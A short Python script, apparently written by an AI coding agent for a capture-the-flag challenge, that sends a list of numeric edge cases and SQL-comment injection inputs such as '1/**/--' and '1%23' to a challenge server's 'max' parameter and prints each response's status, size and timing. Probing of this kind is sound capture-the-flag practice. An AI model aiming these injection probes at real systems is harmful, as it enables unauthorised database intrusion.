#!/usr/bin/env python3
import re
import time
from urllib.parse import quote

import requests


BASE = "http://challenges.ringzer0ctf.com:10189/clients.php?max="
PAYLOADS = [
    "8",
    "9",
    "10",
    "1000000",
    "18446744073709551615",
    "18446744073709551616",
    "999999999999999999999999999999999999",
    "0000000001",
    "01",
    "0x1",
    "0b1",
    "1e0",
    "1.0",
    "+1",
    "%2b1",
    " 1",
    "1 ",
    "1%0a",
    "1%09",
    "1/**/--",
    "1/**/",
    "1--%20",
    "1%23",
]


def compact(text):
    text = re.sub(r"<[^>]+>", " ", text)
    text = re.sub(r"\s+", " ", text)
    return text.strip()


def main():
    s = requests.Session()
    s.headers["User-Agent"] = "codex-ctf-numeric-edges"
    for p in PAYLOADS:
        encoded = p if "%" in p else quote(p, safe="")
        start = time.time()
        r = s.get(BASE + encoded, timeout=15)
        elapsed = time.time() - start
        print(f"=== {p!r} === status={r.status_code} bytes={len(r.content)} t={elapsed:.2f}s")
        print(compact(r.text)[:1200])
        print()


if __name__ == "__main__":
    main()
